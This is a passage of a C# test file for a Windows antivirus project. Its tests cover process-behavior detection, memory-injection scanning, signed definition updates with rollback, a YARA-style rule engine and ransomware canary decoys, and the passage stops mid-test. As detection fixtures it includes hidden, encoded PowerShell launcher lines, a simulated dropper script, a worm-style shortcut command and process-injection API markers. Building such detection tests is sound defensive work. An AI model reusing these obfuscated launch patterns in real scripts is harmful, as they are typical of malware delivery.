        var inspector = new ProcessAndMemorySecurityInspector();

        // 1. Behavioral Detection (Word spawning PowerShell with EncodedCommand vs Normal Explorer spawning Notepad)
        var macroSpawn = inspector.EvaluateParentChildProcessBehavior(
            parentProcessName: "WINWORD.EXE",
            childProcessName: "powershell.exe",
            childCommandLine: "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA==");
        Assert.True(macroSpawn.IsSuspiciousSpawnChain);
        Assert.True(macroSpawn.BehavioralRiskScore >= 90);
        Assert.True(macroSpawn.CanRequestUserApprovedTermination);
        Assert.Contains(macroSpawn.MatchedBehavioralRules, r => r.Contains("BEHAVIOR_PARENT_CHILD_LOLBIN"));
        Assert.Contains(macroSpawn.MatchedBehavioralRules, r => r.Contains("BEHAVIOR_OBFUSCATED_OR_CRADLE_CMD"));

        var normalSpawn = inspector.EvaluateParentChildProcessBehavior(
            parentProcessName: "explorer.exe",
            childProcessName: "notepad.exe",
            childCommandLine: "notepad.exe C:\\Users\\Kiron\\Desktop\\notes.txt");
        Assert.False(normalSpawn.IsSuspiciousSpawnChain);
        Assert.Equal(0, normalSpawn.BehavioralRiskScore);

        // 2. Memory & Loaded Module Scanning (Untrusted Temp DLL + Process Injection API Markers + System Process Safety)
        var hollowingScan = inspector.ScanProcessMemoryAndModuleIndicators(
            processId: 6820,
            processName: "invoice_viewer.exe",
            loadedModulePaths: new[]
            {
                @"C:\Windows\System32\ntdll.dll",
                @"C:\Users\Public\AppData\Local\Temp\stage2_reflective.dll"
            },
            inspectableMemoryOrCommandBuffer: "API sequence: VirtualAllocEx -> WriteProcessMemory -> CreateRemoteThread");
        Assert.False(hollowingScan.IsProtectedSystemProcess);
        Assert.True(hollowingScan.CanRequestUserApprovedTermination);
        Assert.Single(hollowingScan.UntrustedTempOrPublicModules);
        Assert.Equal(3, hollowingScan.DetectedMemoryInjectionIndicators.Count);
        Assert.True(hollowingScan.MemoryAndModuleRiskScore >= 90);

        var protectedLsassScan = inspector.ScanProcessMemoryAndModuleIndicators(
            processId: 640,
            processName: "lsass.exe",
            loadedModulePaths: new[] { @"C:\Windows\System32\lsasrv.dll" },
            inspectableMemoryOrCommandBuffer: null);
        Assert.True(protectedLsassScan.IsProtectedSystemProcess);
        Assert.False(protectedLsassScan.CanRequestUserApprovedTermination);
        Assert.Equal(0, protectedLsassScan.MemoryAndModuleRiskScore);

        // 3. Rootkit Detection Foundation (Anomalous Temp Kernel Driver Path vs Legitimate System32 Driver + Honest Planned State)
        var anomalousDriver = inspector.AuditDriverAndServicePersistencePath(
            serviceOrDriverName: "kp_fake_rootkit_drv",
            binaryImagePath: @"C:\Users\Public\AppData\Local\Temp\hidden_hook.sys",
            isKernelDriverEntry: true);
        Assert.True(anomalousDriver.IsAnomalousPersistencePath);
        Assert.True(anomalousDriver.PersistenceRiskScore >= 80);
        Assert.Equal("Enabled", anomalousDriver.UserModeAuditState);
        Assert.Contains("Planned", anomalousDriver.KernelLevelRootkitRemovalState, StringComparison.OrdinalIgnoreCase);

        var cleanDriver = inspector.AuditDriverAndServicePersistencePath(
            serviceOrDriverName: "WdFilter",
            binaryImagePath: @"C:\Windows\System32\drivers\WdFilter.sys",
            isKernelDriverEntry: true);
        Assert.False(cleanDriver.IsAnomalousPersistencePath);
        Assert.Equal(0, cleanDriver.PersistenceRiskScore);

        // 4. Exploit Protection Foundation (Read-Only Audit of DEP, ASLR, SEHOP, UAC)
        var exploitBaseline = inspector.AuditExploitMitigationBaseline(
            is64BitProcess: true,
            depPermanentFor64Bit: true,
            aslrMandatoryOrBottomUpEnabled: true,
            sehopEnabled: true,
            uacConsentPromptEnabled: true);
        Assert.True(exploitBaseline.DepHardwareNxEnforced);
        Assert.True(exploitBaseline.AslrAddressSpaceRandomizationEnabled);
        Assert.True(exploitBaseline.SehopStructuredExceptionProtectionEnabled);
        Assert.True(exploitBaseline.UacElevationPromptEnabled);
        Assert.Equal(4, exploitBaseline.EnabledMitigationCount);
        Assert.Equal("HARDENED_WINDOWS_EXPLOIT_BASELINE", exploitBaseline.OverallExploitPosture);

        // 5. Advanced Threat Scoring (Explainable Multi-Layer Composite Score 0–100)
        var layeredThreat = inspector.ComputeExplainableLayeredThreatScore(
            staticFileScore: 45,
            behavioralParentChildScore: macroSpawn.BehavioralRiskScore,
            memoryAndModuleScore: hollowingScan.MemoryAndModuleRiskScore,
            persistenceOrDriverScore: anomalousDriver.PersistenceRiskScore);
        Assert.Equal(100, layeredThreat.CompositeThreatScore);
        Assert.Equal("HighConfidenceThreat", layeredThreat.Classification);
        Assert.Equal(4, layeredThreat.ContributingRuleFactors.Count);
        Assert.Contains("Quarantine", layeredThreat.RecommendedResponse, StringComparison.OrdinalIgnoreCase);

        var cleanScore = inspector.ComputeExplainableLayeredThreatScore(0, 0, 0, 0);
        Assert.Equal(0, cleanScore.CompositeThreatScore);
        Assert.Equal("Clean", cleanScore.Classification);
        Assert.Empty(cleanScore.ContributingRuleFactors);
    }

    // =========================================================================
    // 30. PHASE 6 CLOUD & PRIVACY: SIGNED SECURITY UPDATES, UPDATE ROLLBACK,
    //     PRIVACY DASHBOARD, SYSTEM CLEANUP & SECURITY REPORTS
    // =========================================================================
    [Fact]
    public async Task Test30_Phase6CloudAndPrivacy_Rsa2048SignedUpdates_AtomicUpdateRollback_PrivacyDashboard_ConsentEnforcedCleanup_And_CsvJsonDispositionReports()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test30_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            // 1. Signed Security Updates (RSA-2048 SHA-256 Signature Verification + HTTPS + SHA-256 Digest + Offline-Safe Mode)
            var updateMgr = new SecureUpdateManager(Path.Combine(tempRoot, "Updates"));
            var (offlineSafe, offlineAvail, offlineNote) = updateMgr.EvaluateOfflineSafeUpdateStatus("1.0.0", null, isNetworkConnected: false);
            Assert.True(offlineSafe);
            Assert.False(offlineAvail);
            Assert.Contains("OFFLINE_SAFE_ACTIVE", offlineNote);

            byte[] v1Payload = System.Text.Encoding.UTF8.GetBytes("{\"definitions_version\":\"2026.11.01\",\"rules\":42}");
            byte[] v2Payload = System.Text.Encoding.UTF8.GetBytes("{\"definitions_version\":\"2026.11.24\",\"rules\":64}");
            string v2Sha256 = Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(v2Payload)).ToLowerInvariant();

            using var rsa = System.Security.Cryptography.RSA.Create(2048);
            string rsaSigBase64 = SecureUpdateManager.SignPayloadRsa2048Sha256(v2Payload, rsa);
            Assert.True(SecureUpdateManager.VerifyRsa2048Sha256Signature(v2Payload, rsaSigBase64, rsa));
            Assert.False(SecureUpdateManager.VerifyRsa2048Sha256Signature(v1Payload, rsaSigBase64, rsa));

            string targetDefsFile = Path.Combine(tempRoot, "definitions.json");
            await File.WriteAllBytesAsync(targetDefsFile, v1Payload);

            var validManifest = new UpdateManifestPackage(
                ComponentId: "THREAT_INTELLIGENCE",
                Version: "2026.11.24",
                DownloadUrl: "https://github.com/fenibdnew/KIRON-PROHORI/releases/download/v1.0.0/definitions.json",
                ExpectedSha256: v2Sha256,
                PublisherIdentity: SecureUpdateManager.TrustedPublisherIdentity,
                ReleasedAtUtc: DateTimeOffset.UtcNow,
                DigitalSignatureBase64: rsaSigBase64
            );

            var installRecord = await updateMgr.VerifyAndApplyUpdateAsync(
                validManifest,
                v2Payload,
                targetDefsFile,
                currentVersion: "2026.11.01");
            Assert.Equal("VERIFIED_AND_INSTALLED", installRecord.Status);
            Assert.Equal(v2Sha256, installRecord.VerificationHash);
            Assert.True(File.Exists(targetDefsFile + ".known_good"));

            // 2. Update Rollback (Atomic restoration of previous .known_good definitions)
            var rollbackRecord = await updateMgr.RollbackToPreviousVersionAsync(
                componentId: "THREAT_INTELLIGENCE",
                targetInstallFilePath: targetDefsFile,
                currentVersion: "2026.11.24",
                previousVersion: "2026.11.01");
            Assert.Equal("ROLLED_BACK", rollbackRecord.Status);
            Assert.Equal("2026.11.01", rollbackRecord.TargetVersion);
            string restoredContent = await File.ReadAllTextAsync(targetDefsFile);
            Assert.Contains("2026.11.01", restoredContent);

            // 3. Privacy Dashboard (Zero-Telemetry Default, Zero Automatic File Upload, Honest Read-Only Disclosure)
            var privacyMonitor = new PrivacyProtectionMonitor();
            var privacySummary = privacyMonitor.GetPrivacyDashboardSummary();
            Assert.False(privacySummary.TelemetryCollectedByDefault);
            Assert.False(privacySummary.AutomaticFileUploadEnabled);
            Assert.Contains("read-only", privacySummary.HonestUserModeDisclosure, StringComparison.OrdinalIgnoreCase);

            // 4. System Cleanup (Preview Reclaimable Temp Files, Protect Browser Credentials/Documents, Require Explicit Approval)
            var cleanupInspector = new SystemCleanupPreviewInspector();
            Assert.True(SystemCleanupPreviewInspector.IsProtectedPersonalOrBrowserCredentialPath(@"C:\Users\Kiron\Documents\TaxReturn.pdf"));
            Assert.True(SystemCleanupPreviewInspector.IsProtectedPersonalOrBrowserCredentialPath(@"C:\Users\Kiron\AppData\Local\Google\Chrome\User Data\Default\Login Data"));

            string safeTempDir = Path.Combine(tempRoot, "TempCleanupTest");
            Directory.CreateDirectory(safeTempDir);
            string tempArtifact = Path.Combine(safeTempDir, "updater_cache_01.tmp");
            await File.WriteAllTextAsync(tempArtifact, "safe reclaimable temporary cache");

            var cleanupPreview = cleanupInspector.BuildSafeTempCleanupPreview(safeTempDir);
            Assert.Equal(1, cleanupPreview.CandidateTempFileCount);
            Assert.True(cleanupPreview.PreservesBrowserPasswordsCookiesAndDocuments);
            Assert.Throws<InvalidOperationException>(() =>
                cleanupInspector.ExecuteUserApprovedTempCleanup(cleanupPreview.SampleCandidatePaths, userApproved: false)
            );
            int cleanedCount = cleanupInspector.ExecuteUserApprovedTempCleanup(cleanupPreview.SampleCandidatePaths, userApproved: true);
            Assert.Equal(1, cleanedCount);
            Assert.False(File.Exists(tempArtifact));

            // 5. Security Reports (Separated Dispositions + CSV & JSON Disk Export)
            var auditRepo = new LocalSecurityAuditRepository(Path.Combine(tempRoot, "phase6-audit.json"));
            await auditRepo.AppendAuditRecordAsync(
                "MODULE_02_SCANNER", "THREAT_DETECTED", "Trojan.Dropper.FakeAI", @"C:\Temp\sora_setup.exe",
                "aaaa1111", ThreatLifecycleDisposition.Detected, "KironProhori.HeuristicEngine", "Detected suspicious dropper.");
            await auditRepo.AppendAuditRecordAsync(
                "MODULE_06_WEB_GUARD", "PHISHING_BLOCKED", "Phishing.Portal.Verify", "https://phishing-login-verify.kiron-test.invalid",
                "bbbb2222", ThreatLifecycleDisposition.Blocked, "KironProhori.NativeMessagingGuard", "Blocked phishing navigation.");
            await auditRepo.AppendAuditRecordAsync(
                "MODULE_04_QUARANTINE", "THREAT_QUARANTINED", "EICAR-Test-File", @"C:\Downloads\eicar.com",
                "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f", ThreatLifecycleDisposition.Quarantined, "KironProhori.Sha256HashEngine", "Isolated in .kpq vault.");
            await auditRepo.AppendAuditRecordAsync(
                "MODULE_04_QUARANTINE", "THREAT_REMOVED", "Worm.USB.Autorun", @"E:\Autorun.inf",
                "cccc3333", ThreatLifecycleDisposition.Removed, "KironProhori.QuarantineManager", "Permanently removed with user confirmation.");

            var breakdown = auditRepo.GetDispositionSummaryBreakdown();
            Assert.Equal(4, breakdown.TotalAuditRecords);
            Assert.Equal(1, breakdown.DetectedCount);
            Assert.Equal(1, breakdown.BlockedCount);
            Assert.Equal(1, breakdown.QuarantinedCount);
            Assert.Equal(1, breakdown.RemovedCount);
            Assert.Equal(0, breakdown.UnresolvedCount);

            var (csvFile, jsonFile) = await auditRepo.ExportReportsToDirectoryAsync(Path.Combine(tempRoot, "Exports"));
            Assert.True(File.Exists(csvFile));
            Assert.True(File.Exists(jsonFile));
            string exportedCsv = await File.ReadAllTextAsync(csvFile);
            Assert.Contains("Quarantined", exportedCsv);
            Assert.Contains("Removed", exportedCsv);
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 31. PHASE 7 QUALITY ASSURANCE: UNIT & INTEGRATION PIPELINE, WINDOWS 10/11
    //     COMPATIBILITY, PERFORMANCE BENCHMARK, SECURITY REVIEW, INSTALLATION &
    //     UNINSTALLATION TESTS
    // =========================================================================
    [Fact]
    public async Task Test31_Phase7QualityAssurance_UnitAndIntegrationPipeline_WindowsCompatibilityMatrix_PerformanceThroughput_SecurityReview_And_InstallUninstallAudit()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test31_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            var exclusionMgr = new ExclusionManager(Path.Combine(tempRoot, "Exclusions"));
            var quarantineMgr = new QuarantineManager(Path.Combine(tempRoot, "Quarantine"), exclusionMgr);
            var notifyMgr = new SmartNotificationManager();
            var perfGuard = new PerformanceProtectionGuard();
            var pipeline = new ModularScanPipeline(null, exclusionMgr, perfGuard, notifyMgr);
            var auditRepo = new LocalSecurityAuditRepository(Path.Combine(tempRoot, "phase7-audit.json"));
            var procInspector = new ProcessAndMemorySecurityInspector();
            var qaAuditor = new Phase7QualityAssuranceAuditor();

            // 1. Unit & End-to-End Integration Test (Scan -> EICAR Detection -> Quarantine -> Audit Log -> Restore)
            string eicarPath = Path.Combine(tempRoot, "phase7_eicar.com");
            await File.WriteAllTextAsync(eicarPath, Sha256HashEngine.OfficialEicarTestString);

            var scanSession = await pipeline.ScanSingleFileAsync(eicarPath);
            Assert.Single(scanSession.Findings);
            Assert.Contains("EICAR", scanSession.Findings[0].DetectionName, StringComparison.OrdinalIgnoreCase);

            var qRecord = await quarantineMgr.QuarantineFileAsync(scanSession.Findings[0], userConfirmed: true);
            Assert.False(File.Exists(eicarPath));
            await auditRepo.AppendAuditRecordAsync(
                "MODULE_04_QUARANTINE", "QA_INTEGRATION_QUARANTINE", qRecord.DetectionName,
                qRecord.OriginalFilePath, qRecord.Sha256Hash, ThreatLifecycleDisposition.Quarantined,
                "KironProhori.QuarantineManager", "Phase 7 end-to-end integration test.");
            Assert.Single(auditRepo.GetRecords(ThreatLifecycleDisposition.Quarantined));

            var restoredEntry = await quarantineMgr.RestoreQuarantinedFileAsync(qRecord.QuarantineId, userConfirmed: true);
            Assert.True(restoredEntry.IsRestored);
            Assert.True(File.Exists(eicarPath));

            // 2. Windows 10 (x86/x64) & Windows 11 (x64) Compatibility Matrix Verification
            var win10x86 = WindowsPlatformCompatibilityDetector.EvaluatePlatformCompatibility(
                "Microsoft Windows 10.0.19045", 10, 19045,
                System.Runtime.InteropServices.Architecture.X86,
                System.Runtime.InteropServices.Architecture.X86, is64BitOs: false);
            var win10x64 = WindowsPlatformCompatibilityDetector.EvaluatePlatformCompatibility(
                "Microsoft Windows 10.0.19045", 10, 19045,
                System.Runtime.InteropServices.Architecture.X64,
                System.Runtime.InteropServices.Architecture.X64, is64BitOs: true);
            var win11x64 = WindowsPlatformCompatibilityDetector.EvaluatePlatformCompatibility(
                "Microsoft Windows 10.0.22631", 10, 22631,
                System.Runtime.InteropServices.Architecture.X64,
                System.Runtime.InteropServices.Architecture.X64, is64BitOs: true);
            var win11x86Unsupported = WindowsPlatformCompatibilityDetector.EvaluatePlatformCompatibility(
                "Microsoft Windows 10.0.22631", 10, 22631,
                System.Runtime.InteropServices.Architecture.X86,
                System.Runtime.InteropServices.Architecture.X86, is64BitOs: false);

            Assert.True(win10x86.IsSupportedWindowsConfiguration);
            Assert.True(win10x64.IsSupportedWindowsConfiguration);
            Assert.True(win11x64.IsSupportedWindowsConfiguration);
            Assert.False(win11x86Unsupported.IsSupportedWindowsConfiguration);

            // 3. Performance Benchmark Test (64 KB Streaming SHA-256 + Unchanged Clean File Cache Speedup)
            string perfFile = Path.Combine(tempRoot, "perf_benchmark_1mb.bin");
            byte[] oneMbBuffer = new byte[1024 * 1024];
            new Random(42).NextBytes(oneMbBuffer);
            await File.WriteAllBytesAsync(perfFile, oneMbBuffer);

            var sw = System.Diagnostics.Stopwatch.StartNew();
            string digest = await Sha256HashEngine.ComputeFileSha256Async(perfFile);
            sw.Stop();
            Assert.Equal(64, digest.Length);
            Assert.True(sw.ElapsedMilliseconds < 2500, $"1 MB streaming SHA-256 took {sw.ElapsedMilliseconds}ms");

            var perfFileInfo = new FileInfo(perfFile);
            Assert.False(perfGuard.CanSkipUnchangedCleanFile(perfFileInfo));
            perfGuard.RecordCleanFile(perfFileInfo);
            Assert.True(perfGuard.CanSkipUnchangedCleanFile(perfFileInfo));

            // 4. Security Review Compliance Audit
            var secReview = qaAuditor.RunComprehensiveSecurityReview(quarantineMgr, procInspector);
            Assert.True(secReview.ZeroPaidApiDependencyVerified);
            Assert.True(secReview.ZeroDefaultTelemetryVerified);
            Assert.True(secReview.DefenderAndFirewallCoexistenceVerified);
            Assert.True(secReview.QuarantinePathTraversalGuardVerified);
            Assert.True(secReview.CriticalSystemProcessProtectionVerified);
            Assert.True(secReview.HttpsAndSignedUpdatePolicyVerified);
            Assert.True(secReview.AllSecurityReviewControlsPassed);

            // 5. Installation & Uninstallation Contract Verification (Inno Setup KironProhoriSetup.iss)
            string sampleIssContent = @"
MinVersion=10.0.19041
PrivilegesRequired=admin
Root: HKCR; Subkey: ""Drive\shell\KironProhoriScan""
Root: HKCR; Subkey: ""Directory\shell\KironProhoriScan""
Root: HKCR; Subkey: ""*\shell\KironProhoriScan""
ValueData: """"""{app}\KironProhori.Desktop.exe"""" --scan-path """"%1""""""
Filename: ""sc.exe""; Parameters: ""create KironProhoriSecurityService start= delayed-auto""
Filename: ""sc.exe""; Parameters: ""stop KironProhoriSecurityService""; RunOnceId: ""StopKironService""
Filename: ""sc.exe""; Parameters: ""delete KironProhoriSecurityService""; RunOnceId: ""DeleteKironService""
procedure CurUninstallStepChanged(CurUninstallStep: TUninstallStep);
UserDataDir := ExpandConstant('{localappdata}\KironProhori');
MB_YESNO or MB_DEFBUTTON1
";
            var installAudit = qaAuditor.AuditInnoSetupInstallerScript(sampleIssContent);
            Assert.True(installAudit.EnforcesWindows10Build19041Minimum);
            Assert.True(installAudit.EnforcesAdminPrivileges);
            Assert.True(installAudit.RegistersDelayedAutoServiceWithCrashRecovery);
            Assert.True(installAudit.RegistersDriveDirectoryAndFileContextMenus);
            Assert.True(installAudit.StopsAndRemovesServiceOnUninstall);
            Assert.True(installAudit.PromptsUserConsentForQuarantinePreservationOnUninstall);
            Assert.True(installAudit.AllInstallAndUninstallChecksPassed);
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 32. PHASE 8 RELEASE: WINDOWS x86 & x64 BUILD TARGETS, RELEASE PACKAGES,
    //     INSTALLER & UNINSTALLER, SHA-256 CHECKSUMS, RELEASE NOTES & GITHUB
    //     RELEASE AUTOMATION
    // =========================================================================
    [Fact]
    public async Task Test32_Phase8Release_WindowsX86AndX64BuildTargets_ReleasePackages_Sha256Checksums_ReleaseNotes_And_GitHubReleaseAutomation()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test32_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            var releaseMgr = new Phase8ReleasePackagingManager();

            // 1. Windows x86 (Windows 10) and Windows x64 (Windows 10 & 11) Build Target Matrix
            var targets = releaseMgr.GetSupportedReleaseBuildTargets();
            Assert.Equal(2, targets.Count);

            var x64Target = targets.First(t => t.RuntimeIdentifier == "win-x64");
            Assert.True(x64Target.IsSupportedForWindows10);
            Assert.True(x64Target.IsSupportedForWindows11);
            Assert.Equal("KIRON-PROHORI-Setup-x64.exe", x64Target.PrimaryInstallerPackage);

            var x86Target = targets.First(t => t.RuntimeIdentifier == "win-x86");
            Assert.True(x86Target.IsSupportedForWindows10);
            Assert.False(x86Target.IsSupportedForWindows11);
            Assert.Equal("KIRON-PROHORI-Portable-win-x86.zip", x86Target.PortableArchivePackage);

            // 2. Release Packages & Cryptographic SHA-256 Checksum Manifest (SHA256SUMS.txt)
            var releaseArtifacts = new[]
            {
                "KIRON-PROHORI-Setup-x64.exe",
                "KIRON-PROHORI-Portable-win-x64.zip",
                "KIRON-PROHORI-Portable-win-x86.zip",
                "KIRON-PROHORI-Browser-Extension-MV3.zip",
                "Release-Notes.txt"
            };

            foreach (var artifact in releaseArtifacts)
            {
                await File.WriteAllTextAsync(Path.Combine(tempRoot, artifact), $"Verified release artifact payload for {artifact}");
            }

            string sha256SumsPath = await releaseMgr.GenerateSha256SumsManifestAsync(tempRoot, releaseArtifacts);
            Assert.True(File.Exists(sha256SumsPath));

            var (allVerified, verifiedFiles, failedFiles) = await releaseMgr.VerifySha256SumsManifestAsync(tempRoot, sha256SumsPath);
            Assert.True(allVerified);
            Assert.Equal(5, verifiedFiles.Count);
            Assert.Empty(failedFiles);

            // Tamper with one artifact and confirm SHA256SUMS verifier immediately catches the mismatch
            await File.WriteAllTextAsync(Path.Combine(tempRoot, "KIRON-PROHORI-Portable-win-x86.zip"), "tampered archive bytes");
            var (tamperedOk, _, tamperedFailed) = await releaseMgr.VerifySha256SumsManifestAsync(tempRoot, sha256SumsPath);
            Assert.False(tamperedOk);
            Assert.Contains(tamperedFailed, f => f.Contains("KIRON-PROHORI-Portable-win-x86.zip"));

            // 3. Release Notes & GitHub Release Automation Pipeline Verification
            string sampleWorkflowYaml = @"
dotnet publish -c Release -r win-x64 --self-contained true
dotnet publish -c Release -r win-x86 --self-contained true
if ($Channel -eq 'STABLE_V1_0' -and -not $HasProdCert) { WINDOWS_SIGNING_CERT_THUMBPRINT }
& $IsccPath 'desktop-agent/installer/inno-setup/KironProhoriSetup.iss'
Copy-Item 'desktop-agent/artifacts/installer/KIRON-PROHORI-Setup-x64.exe'
Get-FileHash -Algorithm SHA256 -> SHA256SUMS.txt
uses: softprops/action-gh-release@v2
";
            string sampleReleaseNotes = @"
Product Name : KIRON PROHORI
Developer    : ARIFUZZAMAN KIRON
Verify SHA-256 in SHA256SUMS.txt
";
            var pipelineAudit = releaseMgr.AuditGitHubReleaseWorkflowAndNotes(sampleWorkflowYaml, sampleReleaseNotes);
            Assert.True(pipelineAudit.PublishesWindowsX64Build);
            Assert.True(pipelineAudit.PublishesWindows10X86PortableBuild);
            Assert.True(pipelineAudit.EnforcesStableV1AuthenticodeSigningGate);
            Assert.True(pipelineAudit.CompilesInnoSetupInstallerAndUninstaller);
            Assert.True(pipelineAudit.GeneratesCryptographicSha256SumsManifest);
            Assert.True(pipelineAudit.AutomatesGitHubReleasePublication);
            Assert.True(pipelineAudit.ReleaseNotesVerified);
            Assert.True(pipelineAudit.IsReadyForGitHubReleaseV1);
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 33. v2.0.0 MULTI-LAYER YARA-STYLE RULE ENGINE (PE ENTROPY + INJECTION APIS,
    //     LOLBIN OBFUSCATED SCRIPTS, USB WORMS) & ZERO-ACCOUNT GITHUB UPDATER
    // =========================================================================
    [Fact]
    public async Task Test33_V2MultiLayerYaraStyleEngine_PeEntropyInjection_LolBinScripts_UsbWorms_And_GitHubDefinitionUpdaterRollback()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test33_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            var yaraEngine = new YaraStyleRuleEngine();
            Assert.Equal(EngineStatus.Ready, yaraEngine.GetDescriptor().Status);

            // 1. Packed High-Entropy PE binary with suspicious process-injection APIs
            string packedPePath = Path.Combine(tempRoot, "packed_injector.exe");
            byte[] peBytes = new byte[4096];
            new Random(2026).NextBytes(peBytes);
            peBytes[0] = 0x4D; // 'M'
            peBytes[1] = 0x5A; // 'Z'
            byte[] apiMarker = Encoding.ASCII.GetBytes("VirtualAllocEx\0WriteProcessMemory\0CreateRemoteThread\0");
            Array.Copy(apiMarker, 0, peBytes, 128, apiMarker.Length);
            await File.WriteAllBytesAsync(packedPePath, peBytes);

            double entropy = YaraStyleRuleEngine.CalculateShannonEntropy(peBytes);
            Assert.True(entropy >= 7.0, $"Expected high PE Shannon entropy >= 7.0, got {entropy}");
            string peHash = await Sha256HashEngine.ComputeFileSha256Async(packedPePath);
            var peFinding = await yaraEngine.ScanFileAsync(packedPePath, peHash, peBytes.Length);
            Assert.NotNull(peFinding);
            Assert.Equal("YaraRule.PE.PackedProcessInjection", peFinding!.DetectionName);

            // 2. Obfuscated LOLBin script dropper
            string psDropperPath = Path.Combine(tempRoot, "invoice_dropper.ps1");
            await File.WriteAllTextAsync(psDropperPath, "powershell.exe -WindowStyle Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=");
            string psHash = await Sha256HashEngine.ComputeFileSha256Async(psDropperPath);
            var psFinding = await yaraEngine.ScanFileAsync(psDropperPath, psHash, new FileInfo(psDropperPath).Length);
            Assert.NotNull(psFinding);
            Assert.Equal("YaraRule.Script.ObfuscatedLolBinDropper", psFinding!.DetectionName);

            // 3. USB Shortcut Worm (.lnk targeting cmd.exe + autorun.inf)
            string lnkPath = Path.Combine(tempRoot, "MyPhotos.lnk");
            await File.WriteAllTextAsync(lnkPath, "LNK_HEADER_SIM cmd.exe /c start hidden_worm.vbs");
            var lnkFinding = await yaraEngine.ScanFileAsync(lnkPath, await Sha256HashEngine.ComputeFileSha256Async(lnkPath), new FileInfo(lnkPath).Length);
            Assert.NotNull(lnkFinding);
            Assert.Equal("YaraRule.UsbWorm.SuspiciousShortcutTarget", lnkFinding!.DetectionName);

            // 4. Zero-Account GitHub Threat Definition Updater (RSA-2048 + SHA-256 + Automatic Rollback on malformed JSON)
            var updater = new SecureUpdateManager(Path.Combine(tempRoot, "Updates"));
            string targetRulesFile = Path.Combine(tempRoot, "threat-definitions.json");
            await File.WriteAllTextAsync(targetRulesFile, "{\"BundleVersion\":\"1.0.0\",\"MalwareSha256Hashes\":[],\"CustomYaraRules\":[]}");

            using var rsa = System.Security.Cryptography.RSA.Create(2048);
            var validBundle = new GitHubThreatDefinitionBundle(
                BundleVersion: "2.0.1",
                MalwareSha256Hashes: new[] { Sha256HashEngine.OfficialEicarSha256 },
                CustomYaraRules: new[]
                {
                    new YaraStyleCustomRule("RULE-V2-01", "YaraRule.Custom.TestStealer", ThreatSeverity.High, new[] { "KP_V2_CUSTOM_MARKER" }, "Dynamic rule test")
                });
            byte[] bundleBytes = JsonSerializer.SerializeToUtf8Bytes(validBundle);
            string bundleSha = Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(bundleBytes)).ToLowerInvariant();
            string bundleSig = SecureUpdateManager.SignPayloadRsa2048Sha256(bundleBytes, rsa);

            string manifestJson = JsonSerializer.Serialize(new GitHubThreatDefinitionManifest(
                SchemaVersion: "2.0",
                ManifestVersion: "2.0.1",
                ReleasedAtUtc: DateTimeOffset.UtcNow,
                PublisherIdentity: SecureUpdateManager.TrustedPublisherIdentity,
                DownloadUrl: "https://raw.githubusercontent.com/fenibdnew/KIRON-PROHORI/main/definitions/v2.0.1.json",
                RulesPayloadSha256: bundleSha,
                Rsa2048SignatureBase64: bundleSig));

            var (applyRec, appliedBundle) = await updater.VerifyAndApplyGitHubDefinitionBundleAsync(
                manifestJson, bundleBytes, targetRulesFile, "2.0.0", rsa);
            Assert.Equal("VERIFIED_AND_INSTALLED", applyRec.Status);
            Assert.NotNull(appliedBundle);
            Assert.Equal(1, yaraEngine.LoadCustomRules(appliedBundle!.CustomYaraRules));

            // Malformed bundle JSON (even if signed) must automatically roll back to .known_good
            byte[] badJsonBytes = Encoding.UTF8.GetBytes("{ invalid_json_payload");
            string badSha = Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(badJsonBytes)).ToLowerInvariant();
            string badSig = SecureUpdateManager.SignPayloadRsa2048Sha256(badJsonBytes, rsa);
            string badManifestJson = JsonSerializer.Serialize(new GitHubThreatDefinitionManifest(
                "2.0", "2.0.2", DateTimeOffset.UtcNow, SecureUpdateManager.TrustedPublisherIdentity,
                "https://raw.githubusercontent.com/fenibdnew/KIRON-PROHORI/main/definitions/v2.0.2.json",
                badSha, badSig));

            var (rollbackRec, rolledBundle) = await updater.VerifyAndApplyGitHubDefinitionBundleAsync(
                badManifestJson, badJsonBytes, targetRulesFile, "2.0.1", rsa);
            Assert.Equal("ROLLED_BACK", rollbackRec.Status);
            Assert.Null(rolledBundle);
            Assert.Contains("2.0.1", await File.ReadAllTextAsync(targetRulesFile));
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 34. v2.0.0 CANARY RANSOMWARE SHIELD (DECOY DEPLOYMENT & TAMPER ALERT)
    // =========================================================================
    [Fact]
    public void Test34_V2CanaryRansomwareShield_DeploysHiddenDecoys_DetectsTamperAndDeletion_AndCleansUp()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test34_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            using var shield = new RansomwareShieldMonitor();
            var deployed = shield.DeployCanaryDecoyFiles(new[] { tempRoot });
            Assert.Single(deployed);
            Assert.True(File.Exists(deployed[0].CanaryFilePath));

            // Clean verification yields zero alerts
            Assert.Empty(shield.VerifyCanaryIntegrity());

            // Simulate ransomware encrypting/modifying the canary decoy file
            File.SetAttributes(deployed[0].CanaryFilePath, FileAttributes.Normal);
            File.WriteAllText(deployed[0].CanaryFilePath, "ENCRYPTED_BY_SIMULATED_RANSOMWARE_XYZ");

            var alerts = shield.VerifyCanaryIntegrity();
            Assert.Single(alerts);
            Assert.Equal("CANARY_DECOY_TAMPERED", alerts[0].AnomalyCategory);
            Assert.Equal(ThreatSeverity.Critical, alerts[0].Severity);

